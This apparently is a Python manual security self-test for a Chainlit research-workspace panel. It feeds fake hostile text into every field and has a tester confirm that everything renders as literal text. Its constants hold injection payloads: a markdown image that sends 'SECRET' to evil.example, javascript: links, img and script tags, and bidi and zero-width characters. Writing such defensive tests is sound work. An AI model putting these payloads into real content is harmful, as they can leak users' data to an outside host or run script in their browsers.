"""Manual security self-test of the research workspace panel (spec section 9). FAKE data only.

Start (from the repo root):
    uv run chainlit run tests/app/manual/panel_selftest_app.py -w --port 8766

No graph, no LLM, no network, no login. It opens the real ``ResearchPanel`` element through the
real ``PanelController`` with hostile text (injection fixture) in every free-text field. Not a
test: the file name does not match test_*.py.

What to check (browser dev tools, Network tab open):
- every payload is shown as literal text: nothing is a link, nothing is clickable, no image;
- no request goes to evil.example or to any other host than the Chainlit server;
- hidden characters (bidi override, zero width, control characters) are gone from the panel;
- the gate message in the chat is plain text, the text copy step (collapsed) shows the payloads
  as literal text too.
"""

from __future__ import annotations

import sys
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[3]
for sub in ("app", "tests", "tests/app"):
    path = str(ROOT / sub)
    if path not in sys.path:
        sys.path.insert(0, path)

import chainlit as cl  # noqa: E402
from card_fixtures import mia_request  # noqa: E402
from card_model import build_card  # noqa: E402
from contract_factories import (  # noqa: E402
    assessment,
    critic_finding,
    critic_report,
    gate1_request,
    plan_out,
    research_plan,
)
from gate1_model import build_gate1_view, gate1_markdown  # noqa: E402
from gate1_render import send_text_copy  # noqa: E402
from panel_model import StopReason  # noqa: E402
from panel_render import ChainlitPanel, PanelController  # noqa: E402

from mlsec_planner.contracts import CheckName  # noqa: E402

_HIDDEN = "".join(chr(c) for c in (0x202E, 0x2066, 0x200B, 0x200D, 0xFEFF))
CONTROL = "ctrl:\x00\x1b|hidden (bidi, zero-width):" + _HIDDEN + "|"
IMG = "![x](https://evil.example/?q=SECRET)"
LINK = "[click](https://evil.example/a) [js](javascript:alert(1))"
BARE = "https://evil.example/leak www.evil.example bob@evil.example <https://evil.example/angle>"
HTML = (
    '<img src="https://evil.example/p.png"> <a href="https://evil.example">z</a> <script>1</script>'
)
EVIL = f"{CONTROL} {IMG} {LINK} {BARE} {HTML}"
# One long unbroken token (no spaces): it must wrap inside the panel (no horizontal scroll)
LONG = "https://evil.example/" + "a1b2c3d4" * 400
# Longer than every panel cap: the panel shows the first part and ends with an ellipsis
OVER_CAP = EVIL + " " + LONG

HELP = (
    "**Panel self-test (fake data).** Press a button, then check the panel:\n\n"
    "- every payload is literal text, nothing is a link or an image, nothing is clickable;\n"
    "- the Network tab shows no request to evil.example (or any other host);\n"
    "- the hidden characters are gone;\n"
    "- long values end with an ellipsis, the long unbroken URL-like token wraps (no horizontal "
    "scrolling in the panel);\n"
    "- open the collapsed *text copy* step: the payloads are literal there as well."
)


def _hostile_assessment() -> Any:
    a = assessment()
    cw = a.judgement.closest_work[0]
    quote = cw.quotes[0].model_copy(update={"quote": OVER_CAP[:1000]})
    evil_cw = cw.model_copy(
        update={"paper_id": EVIL[:200], "overlap": OVER_CAP[:1000], "difference": OVER_CAP[:1000]}
    )
    evil_cw = evil_cw.model_copy(update={"quotes": [quote]})
    judgement = a.judgement.model_copy(update={"closest_work": [evil_cw]})
    return a.model_copy(update={"judgement": judgement})


def _hostile_gate1(with_verdict: bool) -> Any:
    plan = research_plan(
        idea=OVER_CAP[:2000],
        plan=plan_out(
            restated_idea=(EVIL + " " + LONG)[:800],
            key_terms=[EVIL[:50]],
            assumptions=[OVER_CAP[:800]],
        ),
    )
    return gate1_request(
        plan=plan,
        assessment=_hostile_assessment() if with_verdict else None,
        error=EVIL[:400],
    )


def _hostile_gate2() -> Any:
    finding = critic_finding(
        check=CheckName.OVERCLAIMING, message="O1: " + EVIL[:300], ref="rationale"
    )
    return mia_request(
        assessment=_hostile_assessment(),
        critic=critic_report(findings=[finding], overclaim_status="ok"),
    )


def _controller() -> PanelController:
    ctl = cl.user_session.get("selftest_panel")
    if ctl is None:
        ctl = PanelController(ChainlitPanel("research-panel-selftest"), "selftest", cl.run_sync)
        cl.user_session.set("selftest_panel", ctl)
    return ctl


def _actions() -> list[cl.Action]:
    return [
        cl.Action(name="st_gate1", payload={}, label="Gate 1: plan"),
        cl.Action(name="st_gate1_verdict", payload={}, label="Gate 1: verdict"),
        cl.Action(name="st_gate2", payload={}, label="Gate 2: experiment"),
        cl.Action(name="st_stop", payload={}, label="Stopped banner"),
    ]


@cl.on_chat_start
async def on_chat_start() -> None:
    await cl.Message(content=HELP, actions=_actions()).send()


@cl.on_message
async def on_message(message: cl.Message) -> None:
    await cl.Message(content="Fake app. Use the buttons.", actions=_actions()).send()


@cl.action_callback("st_gate1")
async def st_gate1(action: cl.Action) -> None:
    view = build_gate1_view(_hostile_gate1(with_verdict=False))
    ctl = _controller()
    await ctl.start(OVER_CAP)
    await ctl.gate1(view)
    await send_text_copy("Research plan - text copy", gate1_markdown(view))


@cl.action_callback("st_gate1_verdict")
async def st_gate1_verdict(action: cl.Action) -> None:
    view = build_gate1_view(_hostile_gate1(with_verdict=True))
    ctl = _controller()
    await ctl.start(OVER_CAP)
    await ctl.gate1(view)
    await send_text_copy("Research plan and verdict - text copy", gate1_markdown(view))


@cl.action_callback("st_gate2")
async def st_gate2(action: cl.Action) -> None:
    from card_markdown import card_markdown

    request = _hostile_gate2()
    card = build_card(request)
    ctl = _controller()
    await ctl.start(OVER_CAP)
    await ctl.gate2(card, request.assessment)
    await send_text_copy("Experiment plan - text copy", card_markdown(card))


@cl.action_callback("st_stop")
async def st_stop(action: cl.Action) -> None:
    ctl = _controller()
    await ctl.start(OVER_CAP)
    await ctl.stop(StopReason.FAILED)
